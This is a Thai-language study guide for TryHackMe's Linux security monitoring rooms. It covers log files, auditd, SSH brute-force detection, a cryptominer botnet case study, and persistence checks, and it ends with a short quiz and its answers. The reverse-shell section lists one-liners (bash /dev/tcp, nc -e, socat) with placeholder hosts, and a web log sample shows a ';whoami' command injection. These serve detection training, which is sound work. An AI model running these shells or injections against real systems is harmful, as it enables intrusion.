# โมดูล 10 — Linux Security Monitoring

log ของ Linux และการตามรอยการโจมตีบน server

| # | ห้อง | ระดับ | สิทธิ์ |
|---|---|---|---|
| 10.1 | [Linux Logging for SOC](https://tryhackme.com/room/linuxloggingforsoc) | easy | ฟรี |
| 10.2 | [Linux Threat Detection 1](https://tryhackme.com/room/linuxthreatdetection1) | medium | ฟรี |
| 10.3 | [Linux Threat Detection 2](https://tryhackme.com/room/linuxthreatdetection2) | medium | พรีเมียม |
| 10.4 | [Linux Threat Detection 3](https://tryhackme.com/room/linuxthreatdetection3) | medium | พรีเมียม |

---

## 10.1 Linux Logging for SOC

### ทำงานกับ text log
```bash
less /var/log/syslog
tail -f /var/log/auth.log
grep -i "failed" /var/log/auth.log | wc -l
awk '{print $1,$2,$3,$9}' file | sort | uniq -c
zcat /var/log/auth.log.2.gz | grep Accepted     # ไฟล์ที่ rotate แล้ว
```

### log สำคัญ
| ไฟล์ | เนื้อหา |
|---|---|
| `/var/log/auth.log` (Debian/Ubuntu), `/var/log/secure` (RHEL) | login, sudo, SSH |
| `/var/log/syslog`, `/var/log/messages` | เหตุการณ์ระบบ |
| `/var/log/kern.log` | kernel |
| `/var/log/cron*` | cron (บางระบบอยู่ใน syslog) |
| `/var/log/apt/history.log`, `/var/log/dpkg.log`, `dnf.log` | ติดตั้งโปรแกรม |
| `/var/log/apache2/`, `/var/log/nginx/` | เว็บ |
| `/var/log/wtmp`, `btmp` | อ่านด้วย `last`, `lastb` |
| `~/.bash_history` | คำสั่ง (แก้/ลบได้ เชื่อไม่ได้ทั้งหมด) |

ระบบที่ใช้ systemd: `journalctl -u ssh --since "1 hour ago"`

### Runtime monitoring และ auditd
log ปกติไม่บอกว่ารันคำสั่งอะไร ต้องดักระดับ system call (`execve`, `openat`, `connect`) ด้วย **auditd**, Sysmon for Linux หรือ EDR

```bash
sudo auditctl -w /etc/passwd -p wa -k user_change
sudo auditctl -a always,exit -F arch=b64 -S execve -k exec
sudo ausearch -k exec -i
```
field ที่ใช้บ่อย: `pid`, `ppid`, `auid` (ผู้ใช้ตอน login แม้ sudo แล้วก็ยังตามได้), `exe`, `key`

### เติมเต็มราย task

#### Task 2 · รูปแบบและข้อควรระวังของ text log

บรรทัดทั่วไป: `เวลา  ชื่อเครื่อง  process[pid]: ข้อความ`
- ไม่มีรูปแบบกลาง แต่ละโปรแกรมเขียนต่างกัน
- ถูก rotate และลบตามรอบ
- distro ต่างกัน path ต่างกัน
- root แก้หรือลบได้ จึงควรส่งออกไป SIEM

#### Task 3 · ตัวอย่างบรรทัดใน auth.log

```
sshd[812]: Accepted publickey for deploy from 10.0.0.8 port 51122 ssh2
sshd[913]: Failed password for invalid user test from 203.0.113.7 port 40022 ssh2
sudo:   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
useradd[1201]: new user: name=svc2, UID=1002, GID=1002
CRON[1300]: pam_unix(cron:session): session opened for user root
```
ดูได้ทั้ง login/logout, `su`, `sudo`, การจัดการผู้ใช้ และ cron

#### Task 6 · ทางเลือกแทน auditd

Sysmon for Linux, Falco, osquery, EDR เชิงพาณิชย์ — เลือกตามว่าต้องการ log รูปแบบใดและรับภาระเครื่องได้แค่ไหน

---

## 10.2 Linux Threat Detection 1 — Initial Access

### ผ่าน SSH
```bash
grep "Failed password" /var/log/auth.log | grep -oE "from [0-9.]+" | sort | uniq -c | sort -nr
grep "Accepted" /var/log/auth.log
```
- ล้มเหลวจำนวนมากแล้ว `Accepted password` จาก IP เดิม = ถูกเจาะ
- `Accepted publickey` จาก IP แปลก = key อาจรั่ว
- ป้องกัน: ใช้ key, ปิด password auth และ root login, fail2ban, จำกัด IP

### ผ่านบริการที่เปิดอยู่
เว็บแอป, VPN, ฐานข้อมูลที่มีช่องโหว่
- ดู access/error log หา payload
- ดู process tree: **web server หรือ database เป็น parent ของ `sh`/`bash`** คือสัญญาณเจาะสำเร็จ
```bash
ps -eo pid,ppid,user,cmd --forest
ausearch -i -x /bin/sh
```

### ช่องทางที่ซับซ้อนกว่า
- **Supply chain** — package หรือ dependency ถูกฝังโค้ด
- **Human-led** — admin รันสคริปต์จากอินเทอร์เน็ต (`curl ... | bash`)

### เติมเต็มราย task

#### Task 3 · คำถามที่ต้องตอบเมื่อพบ login SSH

| คำถาม | ดู |
|---|---|
| บัญชีนี้ควร login ไหม | บัญชีคน บัญชีบริการ หรือ automation |
| จาก IP ไหน | ภายใน/ภายนอก, ASN, ชื่อเสียง |
| เคย login แบบนี้ไหม | ประวัติ เวลา วิธี (password/key) |
| ก่อนหน้ามีความพยายามล้มเหลวไหม | brute force |
| หลังเข้าแล้วทำอะไร | คำสั่งและ process |

บัญชี automation ที่จู่ ๆ login จาก IP ใหม่ด้วยรหัสผ่านคือเรื่องผิดปกติ

#### Task 4 · หา payload ใน log ของเว็บ

```
203.0.113.7 - - "GET /ping?host=127.0.0.1 HTTP/1.1" 200
203.0.113.7 - - "GET /ping?host=127.0.0.1;whoami HTTP/1.1" 200
```
`;whoami` ในพารามิเตอร์คือ command injection — ค้นด้วย `grep -E ";|%3B|\|\||&&" /var/log/nginx/access.log` แล้วคัดด้วยตา นอกจากเว็บให้ดู log ของฐานข้อมูล VPN และบริการอื่นที่เปิดอยู่

#### Task 5 · ไล่ process tree ด้วย auditd

```bash
sudo ausearch -i -x whoami          # ใครรัน whoami (ดู ppid)
sudo ausearch -i --pid <ppid>       # พ่อคือใคร
sudo ausearch -i --ppid <pid>       # ลูกมีอะไรบ้าง
```
ไล่ขึ้นจนเจอบริการต้นทาง แล้วไล่ลงดูว่าผู้โจมตีทำอะไรบ้าง

#### Task 6 · ตรวจการเจาะแบบ supply chain และ human-led

ใช้วิธีเดียวกัน: ดู process tree หาว่า package manager, สคริปต์ติดตั้ง หรือ session ของ admin สร้างลูกที่ผิดปกติ (ต่อออกภายนอก, ดาวน์โหลด binary, แตะ credential)

---

## 10.3 Linux Threat Detection 2 — Discovery และเป้าหมายการโจมตี

### คำสั่ง discovery
| ถาม | คำสั่ง |
|---|---|
| ใคร | `id`, `whoami`, `w`, `last` |
| ระบบ | `uname -a`, `cat /etc/os-release`, `lscpu`, `free -h` |
| ผู้ใช้อื่น | `cat /etc/passwd` |
| process/เครือข่าย | `ps aux`, `ss -tulnp`, `ip a` |
| คลาวด์/คอนเทนเนอร์ | อ่าน metadata, `docker ps` |

`lscpu` และ `free` ติดกันมักบอกว่ากำลังประเมินว่าคุ้มขุดเหรียญไหม

### แรงจูงใจ
ขุด crypto, ต่อเข้า botnet (DDoS/proxy), ขโมยข้อมูล, ransomware

### กรณีศึกษาแนว Dota3 (botnet ขุดเหรียญผ่าน SSH)
ลำดับที่ควรมองหา
1. brute force SSH สำเร็จ
2. สำรวจ CPU/หน่วยความจำ
3. เปลี่ยนรหัสผ่าน และเขียนทับ `~/.ssh/authorized_keys` ด้วย key ของผู้โจมตี
4. วางไฟล์ในโฟลเดอร์ซ่อน (เช่น ชื่อขึ้นต้นด้วยจุดใน `/tmp`)
5. ฆ่าโปรแกรมขุดของคู่แข่ง
6. รัน miner และตั้ง cron ให้กลับมาเอง
7. สแกนหา SSH ของเครื่องอื่นต่อ

สัญญาณรวม: CPU พุ่ง, ต่อไป mining pool, process ชื่อเลียนแบบของระบบ

### เติมเต็มราย task

#### Task 3 · discovery เฉพาะทาง และวิธีตรวจ

นอกจากคำสั่งพื้นฐาน ผู้โจมตีอาจหาเฉพาะสิ่งที่ต้องการ: รหัสผ่านในไฟล์ (`grep -ri password`, `find / -name "*.env"`), key ใน `~/.ssh`, เครื่องมือป้องกัน (`ps aux | grep -Ei "edr|falco|clam"`)

ตรวจด้วย auditd: ค้นคำสั่งเหล่านี้ แล้วดูว่า parent คือ shell ของคน หรือของบริการ

#### Task 4 · โจมตีแบบยิงแล้วทิ้ง และการดึงเครื่องมือ

เป้าหมายของการโจมตีอัตโนมัติ: ติดตั้ง miner, ต่อเข้า botnet, ใช้เครื่องเป็น proxy

ดึงเครื่องมือเข้าด้วย `wget`, `curl`, `scp`, `sftp`

ตรวจจาก: traffic ออกไปที่ใหม่, ไฟล์ใหม่, alert จาก antivirus
```bash
sudo ausearch -i -x wget
sudo ausearch -i -x curl
```

#### Task 6 · ตรวจจับการติดตั้ง miner

| แหล่ง | เห็นอะไร |
|---|---|
| auditd | การแตกไฟล์ใน `/tmp`, `chmod +x`, การรัน |
| network | สแกน port 22 ออกจำนวนมาก, ต่อ mining pool |
| EDR | hash ของ miner, พฤติกรรม, CPU |

---

## 10.4 Linux Threat Detection 3 — Shell, Privilege, Persistence

### Reverse shell
เครื่องเหยื่อต่อออกไปหาผู้โจมตีแล้วส่ง shell ให้ รูปแบบที่ต้องจำให้ออก
```
bash -i >& /dev/tcp/<ip>/<port> 0>&1
nc <ip> <port> -e /bin/sh
socat TCP:<ip>:<port> EXEC:sh
python3 -c '... socket ... subprocess ...'
```
จับด้วย: `ss -tnp` เห็น shell มีการเชื่อมต่อ, auditd เห็น command line

### Privilege escalation
`sudo -l`, ไฟล์ SUID (`find / -perm -4000 -type f 2>/dev/null`), ช่องโหว่ kernel/โปรแกรม, ไฟล์ตั้งค่าที่เขียนได้, รหัสผ่านในไฟล์
สัญญาณ: process ของผู้ใช้ธรรมดาแตกลูกที่เป็น `root`

### Persistence ตอนเริ่มระบบ
```bash
crontab -l ; ls /etc/cron* /var/spool/cron*
systemctl list-unit-files --state=enabled
ls -lt /etc/systemd/system/
cat /etc/rc.local ~/.bashrc ~/.profile
```

### Persistence ด้วยบัญชี
- ผู้ใช้ใหม่ (`useradd`), ผู้ใช้ UID 0 เพิ่ม
- เพิ่มเข้ากลุ่ม `sudo`/`wheel`
- เพิ่ม key ใน `authorized_keys`
```bash
awk -F: '$3==0 {print $1}' /etc/passwd
grep -E "useradd|usermod|new user" /var/log/auth.log
```

### การโจมตีแบบเจาะจง
ต่างจาก botnet อัตโนมัติ: ผู้โจมตีพิมพ์เอง สำรวจลึก ย้ายไปเครื่องอื่น ลบร่องรอย และเป้าหมายคือข้อมูล — ต้อง escalate

### เติมเต็มราย task

#### Task 2 · ทำไมต้อง reverse shell

การสั่งผ่านช่องโหว่ทีละคำสั่งไม่สะดวก ผู้โจมตีจึงเปิด shell โต้ตอบกลับไปหาตัวเอง (ขาออกมักผ่าน firewall ง่ายกว่าขาเข้า)

ตรวจ: หา process ที่สร้าง `socat`/`nc`/`bash -i` แล้วไล่ parent ถ้าเป็นบริการเว็บคือเจาะแล้ว คำสั่งหลังจากนั้นจะเป็นลูกของ shell นี้ทั้งหมด

#### Task 3 · ลำดับที่เห็นตอนยกสิทธิ์

1. สำรวจหาช่อง: `sudo -l`, หาไฟล์ SUID, เช็กรุ่น kernel
2. ดาวน์โหลดหรือ compile exploit
3. รัน แล้ว `whoami` ได้ `root`

ตรวจที่ลำดับรวม ไม่ใช่คำสั่งเดี่ยว

#### Task 4 · จับตอนสร้าง persistence

```bash
sudo auditctl -w /etc/crontab -p wa -k persist
sudo auditctl -w /etc/cron.d -p wa -k persist
sudo auditctl -w /etc/systemd/system -p wa -k persist
sudo ausearch -i -k persist
```
กลุ่มอย่าง APT29, Rocke, Sandworm มีรายงานว่าใช้ cron/systemd ฝังตัว

#### Task 5 · persistence ผ่านแอปพลิเคชัน

นอกจากบัญชี OS และ SSH key ผู้โจมตีอาจสร้าง admin ในเว็บแอป ฐานข้อมูล หรือ CMS ซึ่ง log ของ OS ไม่เห็น ต้องตรวจ audit log ของแอปนั้น

#### Task 6 · Linux ในการโจมตีแบบเจาะจง

- เป็นทางเข้า (server ที่เปิดสู่ภายนอก) ก่อนย้ายเข้าเครือข่าย Windows
- จารกรรม: ฝังตัวเงียบบนอุปกรณ์ขอบหรือ server เป็นเวลานาน
- ransomware ที่เล็ง Linux และ hypervisor เช่น ESXi

---

## ทบทวน

1. ไฟล์ log SSH บน Ubuntu กับ RHEL อยู่ที่ไหน
2. `nginx` เป็น parent ของ `bash` บ่งบอกอะไร
3. บอกตำแหน่ง persistence บน Linux มา 3 ที่

<details><summary>เฉลย</summary>

1. `/var/log/auth.log` และ `/var/log/secure`
2. บริการเว็บอาจถูกเจาะแล้ว
3. cron, systemd service, `authorized_keys` (หรือ `.bashrc`, บัญชีใหม่)

</details>
